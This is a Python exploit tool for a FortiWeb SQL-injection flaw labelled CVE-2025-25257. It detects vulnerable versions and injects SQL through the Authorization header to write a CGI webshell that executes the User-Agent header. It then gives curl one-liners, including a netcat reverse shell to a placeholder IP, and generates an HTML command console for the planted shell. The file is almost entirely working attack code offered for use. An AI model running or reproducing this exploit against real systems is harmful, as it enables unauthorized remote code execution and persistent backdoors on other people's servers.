#!/usr/bin/env python3
import os
import sys
import time
import json
import random
import urllib3
import argparse
import threading
import re
from typing import Dict, List, Tuple, Optional, Any
from concurrent.futures import ThreadPoolExecutor, as_completed
try:
    import requests
except ImportError as e:
    print(f"\033[91m[!] Missing dependency: {e}\033[0m")
    print("[!] Install with: pip install requests")
    sys.exit(1)

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

VERSION = "2.2.0"
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
]

VULNERABLE_VERSIONS = {
    "7.6": ["7.6.0", "7.6.1", "7.6.2", "7.6.3"],
    "7.4": ["7.4.0", "7.4.1", "7.4.2", "7.4.3", "7.4.4", "7.4.5", "7.4.6", "7.4.7"],
    "7.2": ["7.2.0", "7.2.1", "7.2.2", "7.2.3", "7.2.4", "7.2.5", "7.2.6", "7.2.7", "7.2.8", "7.2.9", "7.2.10"],
    "7.0": ["7.0.0", "7.0.1", "7.0.2", "7.0.3", "7.0.4", "7.0.5", "7.0.6", "7.0.7", "7.0.8", "7.0.9", "7.0.10"]
}
PATCHED_VERSIONS = {
    "7.6": "7.6.4+",
    "7.4": "7.4.8+",
    "7.2": "7.2.11+",
    "7.0": "7.0.11+"
}

class VersionDetector:
    @staticmethod
    def from_login_page(response_text: str) -> Optional[str]:
        patterns = [
            r'FortiWeb-([\d\.]+)',
            r'v([\d\.]+) build',
            r'version: ([\d\.]+)',
            r'FortiWeb/([\d\.]+)'
        ]
        for pattern in patterns:
            match = re.search(pattern, response_text, re.IGNORECASE)
            if match:
                return match.group(1)
        return None

    @staticmethod
    def from_headers(headers: Dict) -> Optional[str]:
        server = headers.get('Server', '')
        if 'FortiWeb' in server:
            version = server.split('/')[-1]
            if version and version[0].isdigit():
                return version
        return None

    @staticmethod
    def is_vulnerable(version: str) -> Tuple[bool, str]:
        if not version:
            return False, "Unknown"
        for branch, versions in VULNERABLE_VERSIONS.items():
            if version in versions:
                return True, f"Vulnerable (update to {PATCHED_VERSIONS[branch]})"
        if version >= "7.6.4":
            return False, f"Patched ({version})"
        elif version >= "7.4.8":
            return False, f"Patched ({version})"
        elif version >= "7.2.11":
            return False, f"Patched ({version})"
        elif version >= "7.0.11":
            return False, f"Patched ({version})"
        return True, "Possibly vulnerable (not in patch list)"

class FortiWebExploiter:
    def __init__(self, target: str, timeout: int = 10, proxy: str = None):
        self.target = target.rstrip('/')
        self.timeout = timeout
        self.session = self._create_session(proxy)
        self.endpoint = f"{self.target}/api/fabric/device/status"
        self.webshell_path = "/cgi-bin/x.cgi"
        self.webshell_url = f"{self.target}{self.webshell_path}"
        self.version = None
        self.vulnerable = False

    def _create_session(self, proxy: str = None) -> requests.Session:
        session = requests.Session()
        session.headers.update({
            'User-Agent': random.choice(USER_AGENTS),
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.5',
            'Connection': 'keep-alive',
        })
        session.verify = False
        if proxy:
            session.proxies = {'http': proxy, 'https': proxy}
        return session

    def _get_headers(self, payload: str = "") -> Dict:
        return {
            'Authorization': f'Bearer {payload}',
            'User-Agent': random.choice(USER_AGENTS)
        }

    def detect_version(self) -> Optional[str]:
        try:
            resp = self.session.get(self.target, timeout=self.timeout)
            self.version = VersionDetector.from_login_page(resp.text)
            if not self.version:
                self.version = VersionDetector.from_headers(resp.headers)
            if self.version:
                self.vulnerable, _ = VersionDetector.is_vulnerable(self.version)
            return self.version
        except Exception:
            return None

    def test_sqli(self) -> Tuple[bool, Dict]:
        payloads = ["' OR '1'='1", "';SELECT 1-- -", "'/**/OR/**/'1'='1"]
        result = {'vulnerable': False, 'dbms': None, 'time_based': False, 'error_evidence': None}
        for payload in payloads:
            try:
                start = time.time()
                resp = self.session.get(self.endpoint, headers=self._get_headers(payload), timeout=self.timeout)
                elapsed = time.time() - start
                error_keywords = ['SQL syntax', 'mysql', 'ORA-', 'PostgreSQL', 'SQLite']
                for kw in error_keywords:
                    if kw.lower() in resp.text.lower():
                        result['vulnerable'] = True
                        result['error_evidence'] = resp.text[:200]
                        if 'mysql' in resp.text.lower():
                            result['dbms'] = 'MySQL'
                        break
                if elapsed > 5:
                    result['time_based'] = True
                    result['vulnerable'] = True
                if result['vulnerable']:
                    break
            except requests.Timeout:
                result['time_based'] = True
                result['vulnerable'] = True
                break
            except Exception:
                continue
        return result['vulnerable'], result

    def write_webshell(self) -> Tuple[bool, str]:
        shell = """#!/bin/sh
echo "Content-Type: text/html"
echo ""
if [ -n "$HTTP_USER_AGENT" ]; then
    eval $HTTP_USER_AGENT 2>&1
fi
"""
        outfile = f"';SELECT \"{shell}\" INTO OUTFILE '/migadmin{self.webshell_path}'-- -"
        try:
            self.session.get(self.endpoint, headers=self._get_headers(outfile), timeout=self.timeout)
            gadget = """import os
os.system('chmod 755 /migadmin/cgi-bin/x.cgi')
"""
            gadget_payload = f"';SELECT \"{gadget}\" INTO OUTFILE '/var/log/lib/python3.10/pylab.py'-- -"
            self.session.get(self.endpoint, headers=self._get_headers(gadget_payload), timeout=self.timeout)
            trigger = f"{self.target}/api/v2.0/system/status.systemstatus"
            self.session.get(trigger, timeout=self.timeout)
            return True, self.webshell_url
        except Exception as e:
            return False, str(e)

    def execute_command(self, cmd: str) -> Tuple[bool, str]:
        try:
            resp = self.session.get(self.webshell_url, headers={'User-Agent': cmd}, timeout=30)
            if resp.status_code == 200:
                return True, resp.text.strip()
            return False, f"HTTP {resp.status_code}"
        except Exception as e:
            return False, str(e)

    def get_curl_commands(self) -> Dict[str, str]:
        return {
            'test_sqli': f'curl -k -H "Authorization: Bearer \\\' OR \\\'1\\\'=\\\'1" {self.endpoint}',
            'execute_id': f'curl -k -H "User-Agent: id" {self.webshell_url}',
            'execute_ls': f'curl -k -H "User-Agent: ls -la" {self.webshell_url}',
            'download': f'curl -k -H "User-Agent: cat {self.webshell_path}" {self.webshell_url}',
            'reverse_shell': f'curl -k -H "User-Agent: nc -e /bin/sh YOUR_IP YOUR_PORT" {self.webshell_url}'
        }

    def generate_html_shell(self) -> str:
        return f"""<!DOCTYPE html>
<html>
<head>
    <title>FortiWeb Shell - {self.target}</title>
    <style>
        body {{ background: #1e1e1e; color: #d4d4d4; font-family: 'Courier New'; margin: 0; padding: 20px; }}
        #output {{ background: #252526; border: 1px solid #3c3c3c; padding: 10px; height: 400px; overflow-y: scroll; white-space: pre-wrap; }}
        #cmd {{ width: 100%; padding: 8px; background: #3c3c3c; color: #fff; border: none; font-family: 'Courier New'; }}
        .prompt {{ color: #6a9955; }}
    </style>
</head>
<body>
    <h2>FortiWeb RCE <span style="color: #ce9178;">CVE-2025-25257</span></h2>
    <p>Target: <span style="color: #9cdcfe;">{self.target}</span></p>
    <p>Webshell: <span style="color: #9cdcfe;">{self.webshell_url}</span></p>
    <div id="output"></div>
    <div style="margin-top: 10px;">
        <span class="prompt">$</span> <input type="text" id="cmd" placeholder="Enter command..." autofocus>
    </div>
    <script>
        const output = document.getElementById('output');
        const cmdInput = document.getElementById('cmd');
        const webshell = '{self.webshell_url}';
        function execute(cmd) {{
            output.innerHTML += '<span style="color: #6a9955;">$ ' + cmd + '</span>\\n';
            fetch(webshell, {{
                headers: {{ 'User-Agent': cmd }}
            }})
            .then(r => r.text())
            .then(data => {{
                output.innerHTML += data + '\\n';
                output.scrollTop = output.scrollHeight;
            }})
            .catch(err => {{
                output.innerHTML += '<span style="color: #f48771;">Error: ' + err + '</span>\\n';
            }});
        }}
        cmdInput.addEventListener('keypress', function(e) {{
            if (e.key === 'Enter') {{
                execute(this.value);
                this.value = '';
            }}
        }});
        execute('echo "Shell ready"');
    </script>
</body>
</html>"""

def main():
    parser = argparse.ArgumentParser(description='FortiWeb CVE-2025-25257 Exploit')
    parser.add_argument('-t', '--target', required=True, help='Target URL (e.g., https://10.0.0.5)')
    parser.add_argument('--scan', action='store_true', help='Scan only (default if no exploit)')
    parser.add_argument('--exploit', action='store_true', help='Attempt full exploit (RCE)')
    parser.add_argument('--cmd', help='Execute a command after successful RCE')
    parser.add_argument('--proxy', help='HTTP proxy (e.g., http://127.0.0.1:8080)')
    parser.add_argument('--timeout', type=int, default=10, help='Request timeout (seconds)')
    parser.add_argument('--html-shell', action='store_true', help='Generate an HTML shell file')
    args = parser.parse_args()

    exploiter = FortiWebExploiter(args.target, args.timeout, args.proxy)

    if args.scan or not args.exploit:
        print(f"[*] Scanning {args.target}")
        version = exploiter.detect_version()
        if version:
            vuln, status = VersionDetector.is_vulnerable(version)
            print(f"[+] Version detected: {version} - {status}")
        else:
            print("[?] Could not detect version")

        print("[*] Testing SQL injection...")
        sqli, details = exploiter.test_sqli()
        if sqli:
            print("[+] VULNERABLE to SQL injection!")
            if details.get('dbms'):
                print(f"[+] DBMS: {details['dbms']}")
            if details.get('error_evidence'):
                print(f"[+] Evidence: {details['error_evidence'][:100]}")
        else:
            print("[-] Not vulnerable")
            return

    if args.exploit:
        print(f"[*] Starting exploit on {args.target}")
        version = exploiter.detect_version()
        if version:
            vuln, status = VersionDetector.is_vulnerable(version)
            print(f"[+] Version: {version} - {status}")

        print("[*] Writing webshell...")
        success, url = exploiter.write_webshell()
        if not success:
            print(f"[-] Failed to write webshell: {url}")
            return
        print(f"[+] Webshell deployed at: {url}")

        print("[*] Testing RCE with 'id' command...")
        ok, out = exploiter.execute_command('id')
        if ok:
            print("[+] RCE confirmed!")
            print(out)
            if args.cmd:
                print(f"[*] Executing custom command: {args.cmd}")
                ok2, out2 = exploiter.execute_command(args.cmd)
                if ok2:
                    print(out2)
                else:
                    print(f"[-] Command failed: {out2}")
            print("\n[*] Curl commands for manual use:")
            for name, cmd in exploiter.get_curl_commands().items():
                print(f"  {name}: {cmd}")
        else:
            print(f"[-] RCE test failed: {out}")

    if args.html_shell:
        html = exploiter.generate_html_shell()
        fname = f"fortiweb_shell_{int(time.time())}.html"
        with open(fname, 'w', encoding='utf-8') as f:
            f.write(html)
        print(f"[+] HTML shell saved to {fname}")

if __name__ == "__main__":
    main()

#By @Red_Rooted_ghost
